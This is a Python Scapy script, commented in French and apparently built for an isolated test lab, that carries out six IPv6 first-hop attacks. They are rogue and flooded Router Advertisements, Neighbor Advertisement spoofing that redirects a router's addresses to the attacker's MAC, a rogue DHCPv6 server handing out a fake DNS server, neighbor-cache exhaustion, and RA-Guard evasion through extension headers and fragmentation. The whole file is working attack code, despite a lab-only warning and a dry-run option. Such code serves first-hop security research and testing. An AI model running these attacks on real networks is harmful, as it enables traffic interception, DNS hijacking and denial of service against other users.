#!/usr/bin/env python3
"""fhs_attacks.py – attaques du premier saut IPv6 A1 à A6 (composant C2).

!!! À n'utiliser QUE dans le laboratoire isolé (conteneur/espace de noms atk). !!!

    fhs_attacks.py <a1..a6> --duration S --intensity K [--iface eth1] [--dry-run]

  a1  RA frauduleux : atk se déclare routeur par défaut (préférence haute)
  a2  inondation de RA : sources, préfixes et routes aléatoires
  a3  usurpation NA : r1 (fe80::1, 2001:db8:10:10::1) -> MAC de atk
  a4  serveur DHCPv6 pirate : répond aux Information-Request/Solicit avec un faux DNS
  a5  saturation du cache de voisins de r1 : NS depuis des sources aléatoires
  a6  contournement : RA derrière un en-tête Destination Options, et RA fragmenté
Les équivalents THC-IPv6 sont indiqués dans attacks/attack.sh (TOOL=thc).
À la fin, affiche une ligne JSON : {"attack":..., "sent":N, "start":t0, "end":t1}.
"""
import argparse, json, os, random, socket, sys, time

from scapy.config import conf
from scapy.layers.l2 import Ether
from scapy.layers.inet import UDP
from scapy.layers.inet6 import (IPv6, IPv6ExtHdrDestOpt, PadN, ICMPv6ND_RA, ICMPv6ND_NS, ICMPv6ND_NA,
                                ICMPv6NDOptSrcLLAddr, ICMPv6NDOptDstLLAddr, ICMPv6NDOptPrefixInfo,
                                ICMPv6NDOptRouteInfo, fragment6, IPv6ExtHdrFragment)
from scapy.layers.dhcp6 import (DHCP6_Reply, DHCP6_InfoRequest, DHCP6_Solicit, DHCP6_Advertise,
                                DHCP6OptClientId, DHCP6OptServerId, DHCP6OptDNSServers,
                                DHCP6OptDNSDomains, DUID_LL)

ATK_MAC = "02:00:00:00:00:05"
ATK_LL = "fe80::ff:fe00:5"
R1_MAC = "02:00:00:00:00:01"
ALL_NODES_MAC, ALL_NODES = "33:33:00:00:00:01", "ff02::1"
ROGUE_PREFIX, ROGUE_DNS = "2001:db8:dead::", "2001:db8:dead::53"


def rmac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0, 255) for _ in range(5))


def rogue_ra(src_mac=ATK_MAC, src_ip=ATK_LL, prefix=ROGUE_PREFIX, prf=1, route=None):
    p = (ICMPv6ND_RA(prf=prf, routerlifetime=1800, O=1)
         / ICMPv6NDOptSrcLLAddr(lladdr=src_mac)
         / ICMPv6NDOptPrefixInfo(prefix=prefix, prefixlen=64, L=1, A=1, validlifetime=86400, preferredlifetime=14400))
    if route:
        p = p / ICMPv6NDOptRouteInfo(prefix=route, plen=64, prf=1, rtlifetime=1800)
    return p


def build(attack, i):
    """Trame(s) de l'attaque pour l'itération i (sauf a4, réactive)."""
    if attack == "a1":
        return [Ether(src=ATK_MAC, dst=ALL_NODES_MAC) / IPv6(src=ATK_LL, dst=ALL_NODES, hlim=255) / rogue_ra()]
    if attack == "a2":
        m = rmac()
        ll = "fe80::%x:%x" % (random.getrandbits(16), random.getrandbits(16))
        pfx = "2001:db8:%x:%x::" % (random.getrandbits(16), random.getrandbits(16))
        rt = "2001:db8:%x:%x::" % (random.getrandbits(16), random.getrandbits(16))
        return [Ether(src=m, dst=ALL_NODES_MAC) / IPv6(src=ll, dst=ALL_NODES, hlim=255)
                / rogue_ra(src_mac=m, src_ip=ll, prefix=pfx, route=rt)]
    if attack == "a3":
        out = []
        for tgt in ("fe80::1", "2001:db8:10:10::1"):
            out.append(Ether(src=ATK_MAC, dst=ALL_NODES_MAC) / IPv6(src=tgt, dst=ALL_NODES, hlim=255)
                       / ICMPv6ND_NA(tgt=tgt, R=1, S=0, O=1) / ICMPv6NDOptDstLLAddr(lladdr=ATK_MAC))
        return out
    if attack == "a5":
        m = rmac()
        src = "2001:db8:10:10:%x:%x:%x:%x" % tuple(random.getrandbits(16) for _ in range(4))
        return [Ether(src=m, dst=R1_MAC) / IPv6(src=src, dst="2001:db8:10:10::1", hlim=255)
                / ICMPv6ND_NS(tgt="2001:db8:10:10::1") / ICMPv6NDOptSrcLLAddr(lladdr=m)]
    if attack == "a6":
        base = IPv6(src=ATK_LL, dst=ALL_NODES, hlim=255)
        hidden = Ether(src=ATK_MAC, dst=ALL_NODES_MAC) / base / IPv6ExtHdrDestOpt(options=[PadN(optdata=b"\x00" * 4)]) / rogue_ra()
        if i % 2:   # une fois sur deux : RA fragmenté en deux (RFC 6980)
            big = base / IPv6ExtHdrFragment() / rogue_ra()
            frags = fragment6(big, 96)
            return [Ether(src=ATK_MAC, dst=ALL_NODES_MAC) / f for f in frags]
        return [hidden]
    raise ValueError(attack)


RATES = {"a1": 1, "a2": 100, "a3": 5, "a5": 500, "a6": 1}   # trames (ou lots) par seconde, intensité 1


def flood(attack, iface, duration, intensity, dry):
    rate = RATES[attack] * intensity
    sock = None if dry else conf.L2socket(iface=iface)
    sent, i, t0 = 0, 0, time.time()
    while time.time() - t0 < duration:
        for f in build(attack, i):
            if dry:
                print(f.summary())
            else:
                sock.send(f)
            sent += 1
        i += 1
        if dry and i >= 3:
            break
        nxt = t0 + i / rate
        time.sleep(max(0, nxt - time.time()))
    return sent, t0


def dhcp_server(iface, duration, dry):
    """a4 : répond à chaque Information-Request / Solicit avec un faux DNS."""
    from scapy.sendrecv import AsyncSniffer
    sock = conf.L2socket(iface=iface)
    sent = [0]
    srv_duid = DUID_LL(lladdr=ATK_MAC)

    def reply(p):
        if not p.haslayer(UDP) or p[UDP].dport != 547 or p[Ether].src.lower() == ATK_MAC:
            return
        if p.haslayer(DHCP6_InfoRequest):
            msg, cls = p[DHCP6_InfoRequest], DHCP6_Reply
        elif p.haslayer(DHCP6_Solicit):
            msg, cls = p[DHCP6_Solicit], DHCP6_Advertise
        else:
            return
        r = (Ether(src=ATK_MAC, dst=p[Ether].src) / IPv6(src=ATK_LL, dst=p[IPv6].src)
             / UDP(sport=547, dport=546) / cls(trid=msg.trid)
             / DHCP6OptServerId(duid=srv_duid))
        if msg.haslayer(DHCP6OptClientId):
            r = r / DHCP6OptClientId(duid=msg[DHCP6OptClientId].duid)
        r = r / DHCP6OptDNSServers(dnsservers=[ROGUE_DNS]) / DHCP6OptDNSDomains(dnsdomains=["evil.example"])
        sock.send(r); sent[0] += 1

    t0 = time.time()
    if dry:
        print("a4: écoute UDP 547 et répond avec DNS", ROGUE_DNS); return 0, t0
    sn = AsyncSniffer(iface=iface, filter="udp and dst port 547", prn=reply, store=False)
    sn.start(); time.sleep(duration); sn.stop()
    return sent[0], t0


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("attack", choices=["a1", "a2", "a3", "a4", "a5", "a6"])
    ap.add_argument("--iface", default="eth1")
    ap.add_argument("--duration", type=float, default=20)
    ap.add_argument("--intensity", type=float, default=1)
    ap.add_argument("--dry-run", action="store_true", help="affiche les trames sans rien envoyer")
    a = ap.parse_args()
    if a.attack == "a4":
        sent, t0 = dhcp_server(a.iface, a.duration, a.dry_run)
    else:
        sent, t0 = flood(a.attack, a.iface, a.duration, a.intensity, a.dry_run)
    print(json.dumps({"attack": a.attack, "sent": sent, "start": round(t0, 6), "end": round(time.time(), 6),
                      "duration": a.duration, "intensity": a.intensity}))


if __name__ == "__main__":
    main()
